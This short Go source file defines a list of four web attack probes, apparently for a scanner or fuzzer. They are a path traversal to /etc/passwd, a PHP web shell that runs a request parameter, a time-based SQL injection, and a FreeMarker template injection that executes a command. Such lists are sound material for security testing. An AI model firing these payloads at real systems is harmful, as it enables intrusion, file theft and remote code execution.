package main
var probes = []string{
 "/download?file=../../../../etc/passwd",
 `<?php system($_GET["c"]); ?>`,
 "/?id=1%27%20AND%20SLEEP(5)--",
 `${"freemarker.template.utility.Execute"?new()("id")}`,
}
